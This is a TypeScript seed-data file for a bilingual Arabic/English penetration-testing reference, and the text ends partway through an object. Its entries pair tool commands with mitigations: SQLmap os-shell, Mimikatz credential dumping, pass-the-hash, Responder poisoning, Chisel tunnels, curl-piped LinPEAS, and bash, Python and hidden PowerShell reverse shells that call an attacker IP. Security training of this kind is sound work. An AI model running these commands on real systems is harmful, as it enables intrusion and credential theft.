import { CyberEntry, MitrePhase } from '../types/cyber';

export const INITIAL_ENTRIES: CyberEntry[] = [
  {
    id: 'entry-nmap-recon',
    title: 'فحص الشبكات والمنافذ المتقدم باستخدام Nmap',
    titleEn: 'Advanced Network & Port Scanning with Nmap',
    category: 'recon',
    phase: 'Reconnaissance',
    tool: 'Nmap',
    difficulty: 'Beginner',
    targetOS: 'Cross-Platform',
    description: 'أداة الاستطلاع الشبكي الأساسية لفحص المنافذ المفتوحة وتحديد إصدارات الخدمات وأنظمة التشغيل وتشغيل سكربتات محرك NSE للكشف الأولي عن الثغرات.',
    commands: [
      {
        id: 'cmd-nmap-1',
        command: 'nmap -sC -sV -p- -T4 -oN nmap_full.txt <TARGET_IP>',
        description: 'فحص كامل لجميع المنافذ (65535 منفذ) مع كشف إصدارات الخدمات وتشغيل السكربتات الافتراضية وحفظ النتائج.',
        flagsExplanation: '-sC: تشغيل السكربتات الافتراضية | -sV: كشف إصدار الخدمة | -p-: فحص جميع المنافذ 1-65535 | -T4: تسريع وتيرة الفحص'
      },
      {
        id: 'cmd-nmap-2',
        command: 'nmap --script "vuln" -p 80,443,445,3389 <TARGET_IP>',
        description: 'تشغيل تصنيف سكربتات الثغرات الأمنية NSE vuln ضد المنافذ الحساسة الشائعة.',
        flagsExplanation: '--script "vuln": تشغيل جميع سكربتات الكشف عن الثغرات المعروفة (CVEs) المتوفرة في Nmap'
      },
      {
        id: 'cmd-nmap-3',
        command: 'nmap -sU --top-ports 100 -T4 <TARGET_IP>',
        description: 'فحص منافذ بروتوكول UDP لأشهر 100 منفذ شائع لكشف خدمات مثل SNMP و DNS و DHCP.',
        flagsExplanation: '-sU: فحص UDP | --top-ports 100: التركيز على أشهر مئة منفذ UDP فقط لتوفير الوقت'
      }
    ],
    prerequisites: ['صلاحيات Root / Sudo لتنفيذ فحص SYN و UDP'],
    tags: ['nmap', 'port-scanning', 'recon', 'network', 'nse-scripts', 'enumeration'],
    mitreId: 'T1046',
    mitigation: 'إغلاق المنافذ غير المستخدمة وتفعيل جدران الحماية (Firewall) واستخدام أنظمة كشف التسلل IDS/IPS لمراقبة حزم فحص SYN.',
    notes: 'ملاحظة للمختبر: ابدأ دائماً بفحص سريع للمنافذ الشائعة أولاً للبدء بالعمل بينما يكتمل الفحص الشامل -p- في الخلفية.',
    createdAt: '2026-03-01T10:00:00.000Z',
    updatedAt: '2026-03-01T10:00:00.000Z'
  },
  {
    id: 'entry-sqlmap-sqli',
    title: 'استغلال ثغرات حقن قواعد البيانات SQL Injection عبر SQLmap',
    titleEn: 'Automated SQL Injection Exploitation with SQLmap',
    category: 'web',
    phase: 'Initial Access',
    tool: 'SQLmap',
    difficulty: 'Intermediate',
    targetOS: 'Web',
    description: 'أداة أوتوماتيكية متقدمة لاكتشاف واستغلال ثغرات حقن لغة الاستعلام المهيكلة (SQL Injection) وسحب قواعد البيانات وحتى استدعاء أوامر النظام عبر os-shell.',
    commands: [
      {
        id: 'cmd-sqlmap-1',
        command: 'sqlmap -u "http://<TARGET_IP>/vuln.php?id=1" --batch --banner',
        description: 'فحص الرابط مع تمرير المتغير id واختباره وتحديد نوع وإصدار قاعدة البيانات (DBMS Banner).',
        flagsExplanation: '-u: تحديد الرابط | --batch: الإجابة بنعم افتراضياً لجميع الأسئلة | --banner: استخراج ترويسة نوع قاعدة البيانات'
      },
      {
        id: 'cmd-sqlmap-2',
        command: 'sqlmap -r request.txt --dbs --batch',
        description: 'تمرير ملف طلب HTTP Request كامل من Burp Suite لاستخراج أسماء جميع قواعد البيانات.',
        flagsExplanation: '-r: قراءة ملف الطلب الملتقط من البروكسي | --dbs: استعراض جميع قواعد البيانات المتوفرة'
      },
      {
        id: 'cmd-sqlmap-3',
        command: 'sqlmap -r request.txt -D app_db -T users --dump',
        description: 'تفريغ وطباعة بيانات جدول المستخدمين users من قاعدة البيانات المحددة app_db.',
        flagsExplanation: '-D: اسم قاعدة البيانات | -T: اسم الجدول | --dump: استخراج وتفريغ كافة السجلات'
      },
      {
        id: 'cmd-sqlmap-4',
        command: 'sqlmap -r request.txt --os-shell --privileges',
        description: 'محاولة رفع شل على نظام التشغيل إذا كان مستخدم قاعدة البيانات يمتلك صلاحيات الكتابة مثل DBA.',
        flagsExplanation: '--os-shell: محاولة فتح شل تفاعلي على السيرفر | --privileges: فحص صلاحيات المستخدم الحالي لقاعدة البيانات'
      }
    ],
    prerequisites: ['التقاط طلب HTTP يحتوي على مدخل غير مفلتر (Input Parameter) عبر Burp Suite'],
    tags: ['sqli', 'sqlmap', 'web', 'database', 'rce', 'dump', 'owasp-top-10'],
    mitreId: 'T1190',
    cveOrRef: 'CWE-89',
    mitigation: 'استخدام الاستعلامات المهيكلة (Parameterized Queries / Prepared Statements) ومنع دمج مدخلات المستخدم مباشرة في جمل SQL.',
    notes: 'إذا كان هناك WAF (جدار حماية تطبيقات الويب)، استخدم سويتشات الـ Tamper مثل: --tamper=space2comment,between',
    createdAt: '2026-03-01T11:00:00.000Z',
    updatedAt: '2026-03-01T11:00:00.000Z'
  },
  {
    id: 'entry-kerberoasting',
    title: 'هجوم Kerberoasting لاستخراج وتكسير تذاكر الخدمة SPN في Active Directory',
    titleEn: 'Kerberoasting Attack in Active Directory Environments',
    category: 'active_directory',
    phase: 'Credential Access',
    tool: 'Impacket / Rubeus',
    difficulty: 'Advanced',
    targetOS: 'Windows',
    description: 'تقنية في بيئات Active Directory يطلب فيها أي مستخدم موثوق تذكرة TGS لحساب خدمة مرتبط بـ SPN، ثم يتم استخراج التذكرة المشفرة وتكسيرها بدون اتصال (Offline) لكشف كلمة مرور الحساب.',
    commands: [
      {
        id: 'cmd-kerb-1',
        command: 'impacket-GetUserSPNs <DOMAIN>/<USER>:<PASSWORD> -dc-ip <DC_IP> -request -outputfile kerberoast_hashes.txt',
        description: 'طلب تذاكر TGS لجميع حسابات الخدمة وحفظ التجزئات بصيغة متوافقة مع Hashcat من نظام لينكس.',
        flagsExplanation: '-dc-ip: عنوان متحكم النطاق Domain Controller | -request: طلب تذكرة TGS المشفرة | -outputfile: ملف حفظ الهاشات'
      },
      {
        id: 'cmd-kerb-2',
        command: 'Rubeus.exe kerberoast /outfile:hashes.kerberoast',
        description: 'تنفيذ الهجوم مباشرة من داخل بيئة ويندوز باستخدام أداة Rubeus.',
        flagsExplanation: 'kerberoast: الأمر الفرعي لطلب التذاكر | /outfile: تحديد مسار ملف الإخراج'
      },
      {
        id: 'cmd-kerb-3',
        command: 'hashcat -m 13100 -a 0 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force',
        description: 'تكسير هاشات Kerberos 5 TGS المحفوظة باستخدام Hashcat وقائمة rockyou.',
        flagsExplanation: '-m 13100: وضع كسر Kerberos 5 TGS-REP etype 23 | -a 0: هجوم القاموس المباشر (Dictionary Attack)'
      }
    ],
    prerequisites: ['حساب مستخدم عادي في النطاق (Domain User)', 'اتصال مباشر بمتحكم النطاق (KDC Port 88)'],
    tags: ['active-directory', 'kerberos', 'kerberoasting', 'spn', 'tgs', 'hashcat', 'rubeus', 'impacket'],
    mitreId: 'T1558.003',
    mitigation: 'استخدام كلمات مرور طويلة ومعقدة (+25 حرف) لحسابات الخدمة، أو الاعتماد على حسابات الخدمة المدارة Group Managed Service Accounts (gMSA).',
    notes: 'هجوم لا يصدر أي ضجيج على الشبكة لأنه يستخدم وظائف بروتوكول كيربيروس الطبيعية ولا يتطلب صلاحيات مدير.',
    createdAt: '2026-03-01T12:00:00.000Z',
    updatedAt: '2026-03-01T12:00:00.000Z'
  },
  {
    id: 'entry-linpeas-suid',
    title: 'تصعيد الصلاحيات في لينكس عبر فحص LinPEAS واستغلال ملفات SUID',
    titleEn: 'Linux Privilege Escalation via LinPEAS & SUID Binaries',
    category: 'priv_esc',
    phase: 'Privilege Escalation',
    tool: 'LinPEAS / GTFOBins',
    difficulty: 'Intermediate',
    targetOS: 'Linux',
    description: 'منهجية شاملة لفحص وتصعيد الصلاحيات من مستخدم محدود إلى صلاحيات Root عبر البحث عن ملفات بت SUID ذات صلاحيات خاصة أو إعدادات Sudo غير آمنة.',
    commands: [
      {
        id: 'cmd-linpeas-1',
        command: 'curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh',
        description: 'تحميل وتشغيل سكربت LinPEAS مباشرة في الذاكرة لفحص النظام وكشف مسارات التصعيد.',
        flagsExplanation: 'يعمل الفحص التلقائي على تمييز النتائج الخطيرة بلون أحمر غامق وخلفية صفراء (99% PE Vector)'
      },
      {
        id: 'cmd-linpeas-2',
        command: 'find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \\;',
        description: 'البحث اليدوي عن جميع الملفات التنفيذية التي تحتوي على بت الـ SUID في كامل النظام.',
        flagsExplanation: '-perm -4000: تحديد صلاحية SUID (الرقم 4 في الأذونات) | 2>/dev/null: تجاهل رسائل رفض الصلاحية'
      },
      {
        id: 'cmd-linpeas-3',
        command: 'sudo -l',
        description: 'فحص أوامر Sudo المسموح بتشغيلها للمستخدم الحالي بدون كلمة مرور أو بصلاحيات المستخدمين الآخرين.',
        flagsExplanation: 'يظهر سجلات ملف /etc/sudoers الخاصة بحسابك، ابحث عن (ALL) NOPASSWD:'
      }
    ],
    prerequisites: ['الحصول على شل أولي (Initial Foothold) على نظام لينكس'],
    tags: ['linux', 'priv-esc', 'linpeas', 'suid', 'gtfobins', 'sudo', 'local-enumeration'],
    mitreId: 'T1548.001',
    mitigation: 'إلغاء بت SUID عن البرمجيات غير الضرورية ومراجعة ملف sudoers وتجنب منح صلاحيات NOPASSWD لبرمجيات تقبل فتح قذائف (مثل vi, find, less).',
    notes: 'استعن دائماً بموقع GTFOBins (gtfobins.github.io) للبحث عن أي ملف SUID غير مألوف تجده في النظام.',
    createdAt: '2026-03-02T09:00:00.000Z',
    updatedAt: '2026-03-02T09:00:00.000Z'
  },
  {
    id: 'entry-mimikatz-creds',
    title: 'استخراج كلمات المرور والتجزئات من الذاكرة باستخدام Mimikatz',
    titleEn: 'Memory Credential Dumping with Mimikatz in Windows',
    category: 'active_directory',
    phase: 'Credential Access',
    tool: 'Mimikatz',
    difficulty: 'Advanced',
    targetOS: 'Windows',
    description: 'أشهر أداة لاختراق وتفريغ كلمات المرور غير المشفرة (Cleartext) وتجزئات NTLM وتذاكر كيربيروس من ذاكرة خدمة Local Security Authority Subsystem Service (LSASS).',
    commands: [
      {
        id: 'cmd-mimi-1',
        command: 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit',
        description: 'تفعيل صلاحية SeDebugPrivilege واستخراج كلمات المرور وهاشات NTLM لجلسات المستخدمين النشطة.',
        flagsExplanation: 'privilege::debug: تفعيل الامتياز لتعديل العمليات الأخرى | sekurlsa::logonpasswords: تفريغ الذاكرة الخاصة بـ LSASS'
      },
      {
        id: 'cmd-mimi-2',
        command: 'mimikatz.exe "privilege::debug" "lsadump::sam" exit',
        description: 'تفريغ قاعدة بيانات الحسابات المحلية SAM واستخراج تجزئات المدير المحلي Administrator.',
        flagsExplanation: 'lsadump::sam: قراءة مفتاح التشفير من SYSTEM وتفريغ حسابات SAM'
      },
      {
        id: 'cmd-mimi-3',
        command: 'mimikatz.exe "sekurlsa::pth /user:Administrator /domain:<DOMAIN> /ntlm:<NTLM_HASH> /run:powershell.exe"',
        description: 'تنفيذ هجوم Pass-the-Hash لتسجيل الدخول باستخدام هاش NTLM دون الحاجة لمعرفة كلمة المرور الأصلية.',
        flagsExplanation: 'sekurlsa::pth: إنشاء جلسة جديدة وحقن الهاش في بروتوكول NTLM ثم فتح نافذة PowerShell'
      }
    ],
    prerequisites: ['صلاحيات Local Administrator أو SYSTEM على جهاز الضحية'],
    tags: ['mimikatz', 'windows', 'credentials', 'lsass', 'sam', 'pass-the-hash', 'ntlm', 'dumping'],
    mitreId: 'T1003.001',
    mitigation: 'تفعيل LSA Protection (RunAsPPL) لمنع قراءة ذاكرة LSASS، وتطبيق Credential Guard، وتجنب تسجيل دخول Domain Admins على الأجهزة الطرفية.',
    notes: 'تحذير: معظم برامج مكافحة الفيروسات و Windows Defender تكشف Mimikatz فوراً، يمكن استخدام ProcDump أو Dumpert لعمل ميني دمب ثم تحليله بدون اتصال.',
    createdAt: '2026-03-02T14:00:00.000Z',
    updatedAt: '2026-03-02T14:00:00.000Z'
  },
  {
    id: 'entry-ffuf-directory-fuzzing',
    title: 'فحص المسارات ونطاقات الاستضافة الافتراضية عبر FFUF',
    titleEn: 'Web Directory & Virtual Host Fuzzing with FFUF',
    category: 'web',
    phase: 'Reconnaissance',
    tool: 'FFUF',
    difficulty: 'Beginner',
    targetOS: 'Web',
    description: 'أداة فحص سريعة للغاية مكتوبة بلغة Go لاكتشاف المجلدات المخفية، ملفات النسخ الاحتياطية (.bak, .git)، ونطاقات VHosts الفرعية.',
    commands: [
      {
        id: 'cmd-ffuf-1',
        command: 'ffuf -u http://<TARGET_IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -mc 200,204,301,302,307,401,403',
        description: 'فحص المسارات والمجلدات المخفية على خادم الويب باستخدام قائمة SecLists.',
        flagsExplanation: '-u: الرابط مع كلمة FUZZ كمكان التعويض | -w: مسار القاموس | -mc: تصفية رموز الاستجابة المقبولة'
      },
      {
        id: 'cmd-ffuf-2',
        command: 'ffuf -u http://<TARGET_IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -e .php,.txt,.html,.bak,.zip -t 50',
        description: 'فحص المسارات مع تجربة امتدادات ملفات متعددة ومهمة ومسارات نسخ احتياطي.',
        flagsExplanation: '-e: امتدادات الملفات المراد إلحاقها بكل كلمة | -t 50: عدد الـ Threads المتزامنة'
      },
      {
        id: 'cmd-ffuf-3',
        command: 'ffuf -u http://<TARGET_DOMAIN>/ -H "Host: FUZZ.<TARGET_DOMAIN>" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <FILTER_SIZE>',
        description: 'اكتشاف النطاقات الافتراضية (Virtual Hosts) عبر ترويسة Host وتجاهل حجم الصفحة الافتراضية.',
        flagsExplanation: '-H: ترويسة الطلب لتجربة الـ VHost | -fs: فلترة وتجاهل الردود التي تطابق حجماً معيناً (Default page size)'
      }
    ],
    prerequisites: ['تثبيت قواميس SecLists في المسار الافتراضي'],
    tags: ['ffuf', 'web', 'fuzzing', 'directory-bruteforce', 'vhost', 'seclists', 'recon'],
    mitreId: 'T1595',
    mitigation: 'تعطيل استعراض المجلدات (Directory Indexing)، وحذف ملفات النسخ الاحتياطي من سيرفرات الإنتاج، وحظر الطلبات المتكررة ذات معدل الخطأ المرتفع عبر WAF.',
    notes: 'تعتبر FFUF أسرع بشكل ملحوظ من Gobuster و Dirb عند ضبط عدد الخيوط (-t 50-100) بشكل مناسب.',
    createdAt: '2026-03-03T11:00:00.000Z',
    updatedAt: '2026-03-03T11:00:00.000Z'
  },
  {
    id: 'entry-responder-poisoning',
    title: 'تسميم بروتوكولات LLMNR و NBT-NS واعتراض الهاشات عبر أداة Responder',
    titleEn: 'LLMNR & NBT-NS Poisoning and Credential Capture with Responder',
    category: 'network',
    phase: 'Credential Access',
    tool: 'Responder',
    difficulty: 'Intermediate',
    targetOS: 'Network',
    description: 'اعتراض طلبات حل الأسماء الخاطئة في الشبكات المحلية التي تفشل فيها خوادم DNS، والرد بحزم احتيالية تجبر أجهزة الضحايا على إرسال تجزئات NetNTLMv1/v2.',
    commands: [
      {
        id: 'cmd-resp-1',
        command: 'sudo responder -I eth0 -dwv',
        description: 'تشغيل Responder على واجهة الشبكة eth0 في وضع الاستماع والرد التلقائي على طلبات التسميم.',
        flagsExplanation: '-I: تحديد واجهة الشبكة | -d: تفعيل خادم DHCP المزيف | -w: تفعيل خادم WPAD المزيف | -v: طباعة مخرجات تفصيلية (Verbose)'
      },
      {
        id: 'cmd-resp-2',
        command: 'tail -f /usr/share/responder/logs/Responder-Session.log',
        description: 'متابعة سجلات الجلسة والهاشات الملتقطة في الوقت الفعلي.',
        flagsExplanation: 'يحتوي الملف على جميع التجزئات الملتقطة بصيغة NTLMv2-SSP'
      },
      {
        id: 'cmd-resp-3',
        command: 'hashcat -m 5600 -a 0 responder_hashes.txt rockyou.txt',
        description: 'تكسير هاشات NetNTLMv2 الملتقطة عبر وضع Hashcat رقم 5600.',
        flagsExplanation: '-m 5600: وضع تجزئات NetNTLMv2 | -a 0: هجوم القاموس'
      }
    ],
    prerequisites: ['التواجد على نفس الشبكة المحلية (Broadcast Domain) مع أجهزة الضحايا'],
    tags: ['responder', 'llmnr', 'nbt-ns', 'poisoning', 'netntlmv2', 'network-attacks', 'credentials'],
    mitreId: 'T1557.001',
    mitigation: 'تعطيل بروتوكولات LLMNR و NetBIOS عبر Group Policy (GPO)، وتفعيل خاصية SMB Signing لمنع هجمات التتابع (Relay).',
    notes: 'في حال كان توقيع SMB معطلاً على الأجهزة المستهدفة، يمكن إيقاف SMB/HTTP في Responder وتمرير الهاشات إلى ntlmrelayx.py للسيطرة على الأجهزة!',
    createdAt: '2026-03-03T16:00:00.000Z',
    updatedAt: '2026-03-03T16:00:00.000Z'
  },
  {
    id: 'entry-printspoofer-privesc',
    title: 'استغلال امتياز SeImpersonatePrivilege للوصول إلى صلاحية SYSTEM عبر PrintSpoofer',
    titleEn: 'Exploiting SeImpersonatePrivilege via PrintSpoofer in Windows',
    category: 'priv_esc',
    phase: 'Privilege Escalation',
    tool: 'PrintSpoofer',
    difficulty: 'Advanced',
    targetOS: 'Windows',
    description: 'استغلال امتياز انتحال الهوية SeImpersonatePrivilege (المتوفر غالباً لدى حسابات الخدمات مثل IIS APPPOOL و MSSQL) لإنشاء Named Pipe مخادع وانتحال توكن خدمة Spooler للوصول إلى صلاحيات NT AUTHORITY\\SYSTEM الكاملة.',
    commands: [
      {
        id: 'cmd-printspoofer-1',
        command: 'whoami /priv',
        description: 'التحقق من قائمة الامتيازات المتاحة للمستخدم والبحث عن SeImpersonatePrivilege أو SeAssignPrimaryTokenPrivilege.',
        flagsExplanation: 'إذا كانت الحالة Enabled، فالنظام مؤهل فوراً للاستغلال'
      },
      {
        id: 'cmd-printspoofer-2',
        command: 'PrintSpoofer64.exe -i -c cmd.exe',
        description: 'تشغيل أداة PrintSpoofer لفتح موجه أوامر تفاعلي جديد بصلاحيات SYSTEM.',
        flagsExplanation: '-i: التفاعل مع الشل الناتج | -c: الأمر المراد تشغيله (cmd.exe)'
      },
      {
        id: 'cmd-printspoofer-3',
        command: 'whoami',
        description: 'التأكد من الترقية والوصول إلى صلاحيات: nt authority\\system.',
        flagsExplanation: 'يؤكد نجاح انتحال التوكن والتحكم الكامل في الخادم'
      }
    ],
    prerequisites: ['شل على نظام ويندوز حديث (Windows 10 / Server 2016/2019) مع امتياز SeImpersonatePrivilege'],
    tags: ['windows', 'priv-esc', 'seimpersonate', 'printspoofer', 'tokens', 'system', 'named-pipes'],
    mitreId: 'T1134.001',
    cveOrRef: 'T1134',
    mitigation: 'تقييد الحسابات وسحب صلاحيات الانتحال من الحسابات الخدمية غير الضرورية وتعطيل خدمة الطباعة Print Spooler على خوادم الويب وقواعد البيانات.',
    notes: 'أداة PrintSpoofer تتفوق على RottenPotato و JuicyPotato لأنها تعمل على أحدث إصدارات ويندوز وتجاوزت القيود التي وضعتها مايكروسوفت على DCOM.',
    createdAt: '2026-03-04T12:00:00.000Z',
    updatedAt: '2026-03-04T12:00:00.000Z'
  },
  {
    id: 'entry-chisel-tunneling',
    title: 'إنشاء أنفاق SOCKS5 وتخطي الجدران النارية والتحرك الجانبي عبر Chisel',
    titleEn: 'Pivoting & SOCKS5 Tunneling via Chisel',
    category: 'post_exploit',
    phase: 'Lateral Movement',
    tool: 'Chisel',
    difficulty: 'Advanced',
    targetOS: 'Cross-Platform',
    description: 'أداة سريعة وموثوقة لعمل Port Forwarding ونفق SOCKS5 مشفر عبر بروتوكول HTTP/WebSocket للوصول إلى الشبكات الداخلية خلف أجهزة الضحايا.',
    commands: [
      {
        id: 'cmd-chisel-1',
        command: './chisel server -p 8000 --reverse',
        description: 'تشغيل خادم Chisel على جهاز المهاجم (Kali) بانتظار اتصال عكسي.',
        flagsExplanation: '-p 8000: المنفذ المفتوح على جهازك | --reverse: السماح للأجهزة المتصلة بطلب Reverse Port Forwarding'
      },
      {
        id: 'cmd-chisel-2',
        command: './chisel client <ATTACKER_IP>:8000 R:1080:socks',
        description: 'تشغيل العميل على جهاز الضحية المخترق لإنشاء بروكسي SOCKS5 كامل على المنفذ 1080 بجهاز المهاجم.',
        flagsExplanation: 'R:1080:socks: ربط نفق SOCKS عكسي على منفذ 1080 في جهاز المهاجم'
      },
      {
        id: 'cmd-chisel-3',
        command: 'proxychains4 -q nmap -sT -Pn -p 80,445 192.168.100.5',
        description: 'تمرير أوامر الفحص والأدوات عبر البروكسي لفحص أجهزة الشبكة الداخلية المعزولة.',
        flagsExplanation: 'proxychains4: يمرر حركة المرور عبر المنفذ 1080 المعرف في /etc/proxychains4.conf'
      }
    ],
    prerequisites: ['شل على جهاز وسيط (Pivot Host) يمتلك كرتي شبكة (Dual-Homed)'],
    tags: ['chisel', 'pivoting', 'tunneling', 'socks5', 'proxychains', 'lateral-movement', 'internal-network'],
    mitreId: 'T1090',
    mitigation: 'عزل الشبكات الداخلية (Network Segmentation) ومراقبة اتصالات الـ Outbound HTTP غير المعتادة ومنع بروتوكول WebSocket للخوادم الخارجية.',
    notes: 'يفضل استخدام خيار -sT (TCP Connect) مع Nmap عند استخدام Proxychains لأن فحص الـ SYN (-sS) لا يعمل عبر بروكسيات SOCKS.',
    createdAt: '2026-03-05T08:30:00.000Z',
    updatedAt: '2026-03-05T08:30:00.000Z'
  },
  {
    id: 'entry-reverse-shells',
    title: 'أوامر واستدعاء الـ Reverse Shells الأكثر موثوقية في اختبار الاختراق',
    titleEn: 'Essential Reverse Shell One-Liners & Upgrades',
    category: 'post_exploit',
    phase: 'Execution',
    tool: 'Bash / Python / Socat',
    difficulty: 'Beginner',
    targetOS: 'Cross-Platform',
    description: 'مجموعة الأوامر السريعة المباشرة للحصول على قذائف عكسية (Reverse Shell) وترقيتها إلى TTY كامل لتشغيل أدوات مثل su و nano ومفاتيح الأسهم بدون انقطاع.',
    commands: [
      {
        id: 'cmd-rev-1',
        command: 'bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1',
        description: 'أشهر وأبسط أمر Reverse Shell لنظام لينكس باستخدام قدرات Bash الداخلية.',
        flagsExplanation: 'يوجه مجرى المدخلات والمخرجات وأخطاء النظام إلى مقبس شبكة TCP مباشر'
      },
      {
        id: 'cmd-rev-2',
        command: 'python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ATTACKER_IP>",<PORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);\'',
        description: 'أمر بايثون 3 لإنشاء قذيفة عكسية متوافقة عند عدم توفر ميزة /dev/tcp في بيئة الضحية.',
        flagsExplanation: 'يستخدم دوال socket و dup2 لربط منافذ الإدخال والإخراج بقذيفة Bash'
      },
      {
        id: 'cmd-rev-3',
        command: 'python3 -c \'import pty; pty.spawn("/bin/bash")\' ; Ctrl+Z ; stty raw -echo; fg ; export TERM=xterm-256color',
        description: 'خطوات ترقية الشل التفاعلي الكامل (Full TTY Upgrade) لمنع الإغلاق بالضغط على Ctrl+C وتفعيل مفاتيح الأسهم والتنقل.',
        flagsExplanation: 'pty.spawn: يولد واجهة طرفية زائفة | stty raw -echo: يمنع تكرار الحروف ويرسل إشارات التحكم للشل'
      },
      {
        id: 'cmd-rev-4',
        command: 'powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("<ATTACKER_IP>",<PORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()',
        description: 'أمر شل عكسي لويندوز عبر PowerShell في سطر واحد دون الحاجة لملفات تنفيذية.',
        flagsExplanation: '-Exec Bypass: تخطي قيود سياسة التنفيذ | -W Hidden: إخفاء نافذة التشغيل'
      }
    ],
    prerequisites: ['تشغيل منصة استماع مثل nc -lvnp <PORT> على جهازك'],
    tags: ['reverse-shell', 'bash', 'python', 'powershell', 'tty-upgrade', 'foothold', 'post-exploitation'],
    mitreId: 'T1059',
    mitigation: 'تقييد الاتصالات الخارجية في الجدار الناري (Egress Filtering) ومنع تشغيل PowerShell للمستخدمين العاديين وتفعيل قيود Constrained Language Mode.',
    notes: 'احتفظ دائماً بمنفذ شائع مثل 443 أو 80 لجلسات الاستماع لتخطي جدران الحماية التي تحظر المنافذ الغريبة.',
    createdAt: '2026-03-05T10:00:00.000Z',
    updatedAt: '2026-03-05T10:00:00.000Z'
  },
  {
    id: 'entry-bloodhound-ad',
    title: 'رسم خرائط مسارات الهجوم في Active Directory عبر BloodHound و SharpHound',
    titleEn: 'Active Directory Attack Path Mapping with BloodHound',
    category: 'active_directory',
    phase: 'Discovery',
    tool: 'BloodHound',
    difficulty: 'Intermediate',
    targetOS: 'Windows',
    description: 'أداة تعتمد على نظرية المخططات (Graph Theory) لكشف العلاقات والامتيازات الخفية ومسارات الوصول غير المباشرة إلى رتبة Domain Admin في نطاقات Active Directory.',
    commands: [
      {
        id: 'cmd-bh-1',
        command: 'SharpHound.exe -c All --outputdirectory C:\\temp\\',
        description: 'تشغيل أداة الجمع SharpHound من داخل جهاز ويندوز وجمع كافة المجموعات والمستخدمين والصلاحيات والـ ACLs.',
        flagsExplanation: '-c All: جمع كافة بيانات الجلسات والمجموعات والـ Trust والعلاقات | --outputdirectory: مجلد حفظ الملف المضغوط'
      },
      {
        id: 'cmd-bh-2',
        command: 'bloodhound-python -u <USER> -p <PASSWORD> -d <DOMAIN> -dc <DC_HOST> -c All -ns <DC_IP>',
        description: 'جمع بيانات النطاق عن بُعد من بيئة كالي لينكس دون الحاجة لرفع أدوات تنفيذية على جهاز الضحية.',
        flagsExplanation: '-d: اسم النطاق | -dc: اسم متحكم النطاق FQDN | -ns: خادم DNS الخاص بالنطاق'
      },
      {
        id: 'cmd-bh-3',
        command: 'MATCH p=shortestPath((u:User)-[r*1..]->(g:Group {name: "DOMAIN ADMINS@<DOMAIN>"})) RETURN p',
        description: 'استعلام Cypher لاكتشاف أقصر مسار تحكم من أي مستخدم عادي إلى مجموعة مدراء النطاق Domain Admins.',
        flagsExplanation: 'يظهر الحسابات الوسيطة وحقوق مثل GenericAll و WriteDacl و MemberOf التي تتيح السيطرة التدريجية'
      }
    ],
    prerequisites: ['حساب مستخدم عادي في النطاق'],
    tags: ['bloodhound', 'sharphound', 'active-directory', 'graph-theory', 'acl', 'domain-admin', 'attack-path'],
    mitreId: 'T1087.002',
    mitigation: 'تنظيف مجموعات الصلاحيات الزائدة، تفعيل مبدأ الامتيازات الأقل Least Privilege، وتطبيق نموذج Tiered Administrative Model.',
    notes: 'الملف الناتج يكون بامتداد .zip يحوي ملفات JSON، قم بسحبه وإفلاته مباشرة داخل واجهة BloodHound GUI الرسومية.',
    createdAt: '2026-03-06T14:20:00.000Z',
    updatedAt: '2026-03-06T14:20:00.000Z'
  },
  {
    id: 'entry-hashcat-cracking',
    title: 'تكسير التجزئات وكلمات المرور المتقدم باستخدام كرت الشاشة عبر Hashcat',
    titleEn: 'High-Performance GPU Password Cracking with Hashcat',
    category: 'password_cracking',
    phase: 'Credential Access',
    tool: 'Hashcat',
    difficulty: 'Intermediate',
    targetOS: 'Cross-Platform',
    description: 'أسرع أداة في العالم لتكسير كلمات المرور والتجزئات باستخدام قدرات المعالجة المتوازية لكروت الشاشة (GPU) مع دعم لقواعد التعديل (Rules) ومئات خوارزميات التشفير.',
    commands: [
      {
        id: 'cmd-hash-1',
        command: 'hashcat -m 1000 -a 0 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule -O',
        description: 'تكسير تجزئات NTLM لويندوز باستخدام قاموس rockyou مع تطبيق قاعدة التعديل الذكية best64 وتسريع المعالجة.',
        flagsExplanation: '-m 1000: وضع تجزئة NTLM | -a 0: Straight Dictionary | -r best64.rule: تطبيق تحويرات ذكية كإضافة أرقام ورموز | -O: تفعيل التحسين الأقصى للسرعة'
      },
      {
        id: 'cmd-hash-2',
        command: 'hashcat -m 1800 -a 0 linux_hashes.txt rockyou.txt',
        description: 'تكسير تجزئات كلمات مرور مستخدمي لينكس بصيغة SHA-512 ($6$) المستخرجة من ملف /etc/shadow.',
        flagsExplanation: '-m 1800: خوارزمية SHA512-Crypt المستخدمة في لينكس الحديث'
      },
      {
        id: 'cmd-hash-3',
        command: 'hashcat -m 22000 -a 0 wpa.hc22000 rockyou.txt',
        description: 'تكسير مصافحات شبكات الوايرلس WPA/WPA2/WPA3 PMKID الملتقطة بصيغة hc22000 الحديثة.',
        flagsExplanation: '-m 22000: صيغة التجزئة الموحدة لشبكات Wi-Fi WPA-PBKDF2-PMKID'
      }
    ],
    prerequisites: ['كرت شاشة يدعم OpenCL أو CUDA ومثبت عليه التعريفات الرسمية'],
    tags: ['hashcat', 'password-cracking', 'gpu', 'ntlm', 'sha512', 'wpa2', 'rules', 'rockyou'],
    mitreId: 'T1110.002',
